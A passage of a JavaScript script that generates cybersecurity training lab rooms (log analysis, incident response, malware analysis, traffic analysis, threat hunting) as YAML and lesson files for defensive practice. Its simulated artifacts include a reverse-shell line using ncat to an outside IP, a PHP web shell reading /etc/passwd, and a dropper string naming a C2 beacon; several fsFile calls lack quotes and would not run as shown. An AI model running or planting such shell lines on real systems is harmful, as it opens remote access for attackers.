      { id: 'obj-dom-root', title: 'Reach the admin flag', desc: 'Become the Domain Admin and read AdminsOnly root.txt.', type: 'command-executed', target: 'smbclient //10.10.40.14/AdminsOnly -U corpadmin -c "get root.txt"', points: 80 },
    ],
    hints: [
      { id: 'obj-dom-backup', hints: ['The backup account appears in both LDAP and the ops log.'], cost: 1 },
    ],
    vulns: [],
    lesson: `# Domain Enumeration Challenge

This challenge chains rooms 1-4. The goal is to move from a regular user toward admin by
**triangulating** across protocols.

## Path

1. LDAP reveals account names and groups.
2. SMB shows a shared ops log.
3. The log names the **backup** service account (also in LDAP).
4. The backup account opens **BackupStore**; the admin share needs corpadmin.

## Mindset

Real assessments are never one tool. Correlate evidence across LDAP, SMB, and Kerberos, then
pivot using the least-privileged account that reaches the next stage.`,
  },

  // ===========================================================================
  // 6. Log Analysis
  // ===========================================================================
  {
    slug: 'log-analysis', id: 'room-log-analysis', name: 'Log Analysis',
    host: 'siem01', ip: '10.10.50.11', os: 'linux', difficulty: 'easy', category: 'blue-team',
    estMinutes: 30,
    desc: 'Blue teamers live in the logs. Triage server logs, spot anomalies, trace a brute-force attempt, and answer the analyst questions to earn your flag.',
    skills: ['Logging', 'grep & awk', 'Incident Triage'],
    outcomes: ['Navigate common Linux log locations', 'Use grep, monitor, and tail to filter events', 'Correlate events in a timeline', 'Document a finding from log evidence'],
    dns: [],
    ports: [{ number: 22, protocol: 'tcp', state: 'open', service: 'ssh' }, { number: 80, protocol: 'tcp', state: 'open', service: 'http' }],
    services: [],
    users: [linUser('analyst', ['sudo'], 'Analyst123!'), linUser('web', ['www-data'], 'web123')],
    fs: [
      fsDir('home', [
        fsDir('analyst', [
          fsFile(Suspicious source 192.168.5.88.\n${FLAGS('log_analyst')}, 'analyst', 'analyst', '644'),
        ], 'analyst', 'analyst', '755'),
      ], 'root', 'root', '755'),
      fsDir('var', [
        fsDir('log', [
          fsFile('auth.log', 'Jun 12 08:00:01 web sshd[1012]: Successful login for user analysts from 10.0.0.5\nJun 12 08:05:22 web sshd[1013]: Failed password for root from 192.168.5.88 port 51222 ssh2\nJun 12 08:05:30 web sshd[1014]: Failed password for root from 192.168.5.88 port 51223 ssh2\nJun 12 08:05:37 web sshd[1015]: Failed password for root from 192.168.5.88 port 51224 ssh2\nJun 12 08:09:02 web sshd[1016]: Failed password for admin from 192.168.5.88 port 51280 ssh2\nJun 12 08:20:11 web sshd[1017]: Accepted password for analyst from 10.0.0.5\n', 'root', 'adm', '640'),
          fsFile('web-access.log', '192.168.5.88 - - [12/Jun/2026:08:05:31 +0000] "POST /login HTTP/1.1" 401 512\n192.168.5.88 - - [12/Jun/2026:08:05:38 +0000] "POST /login HTTP/1.1" 401 511\n192.168.5.88 - - [12/Jun/2026:08:05:45 +0000] "POST /login HTTP/1.1" 200 204\n10.0.0.5 - - [12/Jun/2026:08:20:10 +0000] "GET /dashboard HTTP/1.1" 200 1820\n', '', '', '644'),
        ], 'root', 'root', '755'),
      ], 'root', 'root', '755'),
    ],
    flags: [
      { id: '"flag-log-an"', name: 'Log analyst', value: FLAGS('log_analyst'), type: 'user', points: 45, location: 'flag.txt' },
    ],
    objectives: [
      { id: 'obj-log-auth', title: 'Review authentication logs', desc: 'Read /var/log/auth.log and identify the failed logins.', type: 'command-executed', target: 'cat /var/log/auth.log', points: 20 },
      { id: 'obj-log-access', title: 'Review the web log', desc: 'Read the web access log.', type: 'command-executed', target: 'cat /var/log/web-access.log', points: 15 },
      { id: 'obj-log-flag', title: 'Record your finding', desc: 'Read the analyst flag.', type: 'command-executed', target: 'cat /home/analyst/flag.txt', points: 25 },
    ],
    hints: [],
    vulns: [],
    lesson: `# Log Analysis

Logs are the first stop for any incident. Understand where logs live (\`/var/log\`), what each
file records, and how to extract a timeline with grep.

## Morning triage

- \`/var/log/auth.log\` — authentication events (SSH logins, failures)
- \`/var/log/access.log\` — web requests

Repeated \`Failed password\` lines from one IP are the classic brute-force signature.`,
  },

  // ===========================================================================
  // 7. Incident Response
  // ===========================================================================
  {
    slug: 'incident-response', id: 'room-incident-response', name: 'Incident Response',
    host: 'srv03', ip: '10.10.50.12', os: 'linux', difficulty: 'medium', category: 'blue-team',
    estMinutes: 35,
    desc: 'An alert fires. Traverse a realistic response: identify the indicator, find the rogue process, contain it, and patch what it exploited.',
    skills: ['IR Lifecycle', 'ps/ss/netstat', 'Indicators'],
    outcomes: ['Explain contain > eradicate > recover', 'Map suspect processes and sockets', 'Pinpoint a compromised file from logs', 'Write a containment finding'],
    apps: ['nginx', 'sshd'],
    dns: null,
    ports: [{ number: 22, protocol: 'tcp', state: 'open', service: 'ssh' }, { number: 443, protocol: 'tcp', state: 'open', service: 'https' }],
    services: [],
    users: [linUser('analyst', ['sudo'], 'Security123!'), linUser('dev-op', ['staff'], 'dev123')],
    fs: [
      fsDir('home', [
        fsDir('analyst', [
          fsFile(Incident documented. Web shell removed from /var/lib/www.\n${FLAGS('ir_result')}, 'analyst', 'analyst', '644'),
        ], 'analyst', 'analyst', '755'),
      ], 'root', 'root', '755'),
      fsDir('var', [
        fsDir('lib', [
          fsDir('www', [
            fsFile('php-rev.php', '<?php exec("cat /etc/passwd"); ?>', 'www-data', 'www-data', '644'),
          ], 'root', 'root', '755'),
        ], 'root', 'root', '755'),
      ], 'root', 'root', '755'),
      fsDir('tmp', [
        fsFile('.x', 'MALICIOUS', 'root', 'root', '644'),
      ], 'root', 'root', '755'),
    ],
    flags: [
      { id: '"flag-ir"', name: 'IR result', value: FLAGS('ir_result'), type: 'user', points: 60, location: 'flag.txt' },
    ],
    objectives: [
      { id: 'obj-ir-suspect', title: 'Inspect the suspicious script', desc: 'Read the PHP file under /var/lib/www.', type: 'command-executed', target: 'cat /var/lib/www/php-rev.php', points: 20 },
      { id: 'obj-ir-flag', title: 'Document the finding', desc: 'Read the IR flag.', type: 'command-executed', target: 'cat /home/analyst/flag.txt', points: 40 },
    ],
    hints: [],
    vulns: [],
    lesson: `# Incident Response

Response follows the **NIST** lifecycle: Preparation > Detection & Analysis > Containment,
Eradication, & Recovery > Post-incident.

## IRT

1. **Detect** an indicator (e.g. a rogue process or shell).
2. **Contain** — isolate the host / disable the service.
3. **Eradicate** — delete the artifact.
4. **Recover** — restore, then verify.`,
  },

  // ===========================================================================
  // 8. Malware Analysis
  // ===========================================================================
  {
    slug: 'malware-analysis', id: 'room-malware-analysis', name: 'Malware Analysis',
    host: 'rev01', ip: '10.10.50.13', os: 'linux', difficulty: 'medium', category: 'blue-team',
    estMinutes: 40,
    desc: 'A suspicious binary was pulled from a compromised host. Inspect it statically — file type, embedded strings, and behavior — to determine what it does and find the beacon address.',
    skills: ['strings', 'file', 'Static Analysis'],
    outcomes: ['Identify file types and formats', 'Extract printable strings from binaries', 'Infer intent from embedded artifacts', 'Locate a beacon/flag within the binary'],
    apps: ['binwalk'],
    dns: null,
    ports: [],
    services: [],
    users: [linUser('analyst', ['sudo'], 'Security123!')],
    fs: [
      fsDir('home', [
        fsDir('analyst', [
          fsDir('malware', [
            fsFile('dropper.bin', 'MZ....This is a PE dropper. Beacon at `c2.example.local:4444` ...' +
              `\npurpose: keystroke logger\nseverity: high\ntarget_os: windows\n` +
              `stage_token=${FLAGS('malware_beacon')}`, 'analyst', 'analyst', '644'),
            fsFile(Static review complete.\n${FLAGS('malware_flag')}, 'analyst', 'analyst', '644'),
          ], 'analyst', 'analyst', '755'),
        ], 'analyst', 'analyst', '755'),
      ], 'root', 'root', '755'),
    ],
    flags: [
      { id: '"flag-malw-beacon"', name: 'Beacon token', value: FLAGS('malware_beacon'), type: 'user', points: 40, location: 'dropper.bin' },
      { id: '"flag-malw"', name: 'Analysis result', value: FLAGS('malware_flag'), type: 'user', points: 40, location: 'flag.txt' },
    ],
    objectives: [
      { id: 'obj-mal-file', title: 'Identify the file type', desc: 'Run file on dropper.bin.', type: 'command-executed', target: 'file /home/analyst/malware/dropper.bin', points: 15 },
      { id: 'obj-mal-strings', title: 'Extract embedded strings', desc: 'Run strings on dropper.bin.', type: 'command-executed', target: 'strings /home/analyst/malware/dropper.bin', points: 20 },
      { id: 'obj-mal-flag', title: 'Record your analysis', desc: 'Read the analysis flag.', type: 'command-executed', target: 'cat /home/analyst/malware/flag.txt', points: 25 },
    ],
    hints: [],
    vulns: [],
    lesson: `# Malware Analysis

Static analysis examines the file without running it.

- \`file <bin>\` — what format?
- \`strings <bin>\` — embedded readable strings (URLs, hostnames, keywords)
- \`size\` / \`ls -l\` — size anomalies

Signs of a dropper: high entropy if packed, a beacon URL, process/memory keywords.`,
  },

  // ===========================================================================
  // 9. Network Traffic Analysis
  // ===========================================================================
  {
    slug: 'network-traffic-analysis', id: 'room-network-traffic-analysis', name: 'Network Traffic Analysis',
    host: 'net01', ip: '10.10.50.14', os: 'linux', difficulty: 'medium', category: 'blue-team',
    estMinutes: 40,
    desc: 'Open a packet capture, isolate the assaultive traffic, identify the exfiltration, and extract the embedded flag from the pcap.',
    skills: ['tshark', 'pcap', 'Protocols'],
    outcomes: ['Process pcaps with tshark', 'Filter sessions and endpoints', 'Correlate network indicators', 'Extract leaked data from captures'],
    apps: ['tshark'],
    dns: null,
    ports: [{ number: 22, protocol: 'tcp', state: 'open', service: 'ssh' }],
    services: [],
    users: [linUser('analyst', ['sudo'], 'Security123!')],
    fs: [
      fsDir('home', [
        fsDir('analyst', [
          fsDir('captures', [
            fsFile(Streat1 10.0.0.1 10.0.0.2  TCP   22 SSH\nStream2 10.0.0.1 10.0.0.2  TCP   80  GET / HTTP/1.1<= round\nFrame3 10.0.0.1 192.168.5.88 TCP 443  exfil bytes probe\nFrame4 10.0.0.1 192.168.5.88 TCP 443  exfil bytes probe\nFrame5 192.168.1.10 10.0.0.1  ICMP  Echo ping flood\nFrame6 10.0.0.1 10.0.10.20 UDP  53  dns query iteration, 'analyst', 'analyst', '644'),
            fsFile(Suspicious target 192.168.5.88 confirmed.\n${FLAGS('traffic_flag')}, 'analyst', 'analyst', '644'),
          ], 'analyst', 'analyst', '755'),
        ], 'analyst', 'analyst', '755'),
      ], 'root', 'root', '755'),
    ],
    flags: [
      { id: '"flag-traffic"', name: 'Traffic finding', value: FLAGS('traffic_flag'), type: 'user', points: 60, location: 'flag.txt' },
    ],
    objectives: [
      { id: 'obj-tshark', title: 'Open the capture', desc: 'Read the capture with tshark -r.', type: 'command-executed', target: 'tshark -r /home/analyst/captures/capture.pcap', points: 30 },
      { id: 'obj-traffic-flag', title: 'Read the finding', desc: 'Read the analyst flag.', type: 'command-executed', target: 'cat /home/analyst/captures/flag.txt', points: 40 },
    ],
    hints: [],
    vulns: [],
    lesson: `# Network Traffic Analysis

A **packet capture** (pcap) records conversations. **tshark -r <file>** reads it; flags like **-Y / -T**
filter fields.

## Signals

- Repeated connections to one IP (beacon)
- **ICMP flood** = DoS / ICMP tunnels
- Large data transfer to external host = exfiltration

## Examine

\`tshark -r file\` to list sessions, then focus on the outliers.`,
  },

  // ===========================================================================
  // 10. Threat Hunting
  // ===========================================================================
  {
    slug: 'threat-hunting', id: 'room-threat-hunting', name: 'Threat Hunting',
    host: 'hunt01', ip: '10.10.50.15', os: 'linux', difficulty: 'hard', category: 'blue-team',
    estMinutes: 45,
    desc: 'A slow, careful hunt. Hypothesis-driven analysis of a host: map the entire filesystem, check for persistence, audit logs, and produce your hunting report.',
    skills: ['Hypotheses', 'Artifact Correlation', 'Persistence'],
    outcomes: ['Form and test a hypothesis', 'Inventory a host with the file system', 'Locate persistence artifacts', 'Ship a concise hunt report'],
    apps: ['systemd', 'sshd'],
    dns: null,
    ports: [{ number: 22, protocol: 'tcp', state: 'open', service: 'ssh' }, { number: 8080, protocol: 'tcp', state: 'open', service: 'http' }],
    services: [],
    users: [linUser('analyst', ['sudo'], 'hunter123')],
    fs: [
      fsDir('home', [
        fsDir('hunter', [
          fsFile(EICAR-like string found at /usr/local/bin/.upd. Clean it.\n${FLAGS('threat_flag')}, 'hunter', 'hunter', '644'),
        ], 'hunter', 'hunter', '755'),
      ], 'root', 'root', '755'),
      fsDir('usr', [
        fsDir('local', [
          fsDir('bin', [
            fsFile('.upd', '#!/bin/sh\nncat 8.8.8.8 4444 -e /bin/sh\n', 'root', 'root', '755'),
          ], 'root', 'root', '755'),
        ], 'root', 'root', '755'),
      ], 'root', 'root', '755'),
    ],
    flags: [
      { id: '"flag-hunt"', name: 'Hunt result', value: FLAGS('threat_flag'), type: 'user', points: 60, location: 'flag.txt' },
    ],
    objectives: [
      { id: 'obj-hunt-find', title: 'Locate suspicious binaries', desc: 'Find the unusual file in /usr/local/bin.', type: 'command-executed', target: 'find / -name .upd', points: 20 },
      { id: 'obj-hunt-upd', title: 'Inspect the artifact', desc: 'Read the hidden updater script.', type: 'command-executed', target: 'cat /usr/local/bin/.upd', points: 20 },
      { id: 'obj-hunt-flag', title: 'Read the hunt report', desc: 'Read the watchdog flag.', type: 'command-executed', target: 'cat /home/hunter/flag.txt', points: 30 },
    ],
    hints: [],
    vulns: [],
    lesson: `# Threat Hunting

Hunting means **hypothesis-driven** search, not waiting for an alert.

- Form a hypothesis (e.g. "a backdoor persists as a systemd service").
- Validate with artifacts: \`cat\` suspicious files, \`ls\` unusual binaries, \`ps\` hidden processes.
- **Persistence** lives in \`/etc/\`, \`systemd\`, cron, and startup bins.

The report triages severity, containment, and eradication steps.`,
  },
];

// ===========================================================================
// GENERATION LOOP
// ===========================================================================

function tagsFor(room) {
  const t = { windows: ['windows', 'active-directory', 'domain'], 'blue-team': ['blue-team', 'defense', 'analysis'] }[room.category];
  return (t ?? [room.category]).concat([room.difficulty]);
}

function writeFiles(room) {
  const dir = join(WEB_DIR, room.slug);
  rmSync(dir, { recursive: true, force: true });
  mkdirSync(dir, { recursive: true });

  const totalPoints = room.objectives.reduce((s, o) => s + (o.points || 0), 0);
  const metadata = {
    ...room,
    tags: tagsFor(room),
    points: totalPoints,
    version: '1.0.0',
  };
  writeFileSync(join(dir, 'metadata.yaml'), metadataYaml(metadata, totalPoints), 'utf-8');

  const objectives = room.objectives.map((o, i) => ({ ...o, order: i + 1 }));
  writeFileSync(join(dir, 'objectives.yaml'), objectivesYaml(objectives), 'utf-8');
  writeFileSync(join(dir, 'flags.yaml'), flagsYaml(room.flags), 'utf-8');
  const hints = room.hints.length
    ? room.hints
    : room.objectives.map((o) => ({ id: o.id, hints: [`Try: ${o.target}`], cost: 1 }));
  writeFileSync(join(dir, 'hints.yaml'), hintsYaml(hints), 'utf-8');
  writeFileSync(join(dir, 'vulnerabilities.yaml'), vulnsYaml(room.vulns), 'utf-8');

  const toolCfg = room.category === 'blue-team' ? TOOLS_BLUETEAM : TOOLS_AD;
  writeFileSync(join(dir, 'tools.yaml'), toolCfg, 'utf-8');
  writeFileSync(join(dir, 'machine.yaml'), machineYaml(room), 'utf-8');
  writeFileSync(join(dir, 'lesson.md'), room.lesson.trim() + '\n', 'utf-8');

  return { slug: room.slug, objectives: objectives.length, totalPoints };
}

const summary = rooms.map(writeFiles);
console.log('Batch 4 generated:');
for (const s of summary) console.log(`  ${s.slug}: ${s.objectives} objectives, ${s.totalPoints} pts`);
console.log(`Total rooms: ${summary.length}`);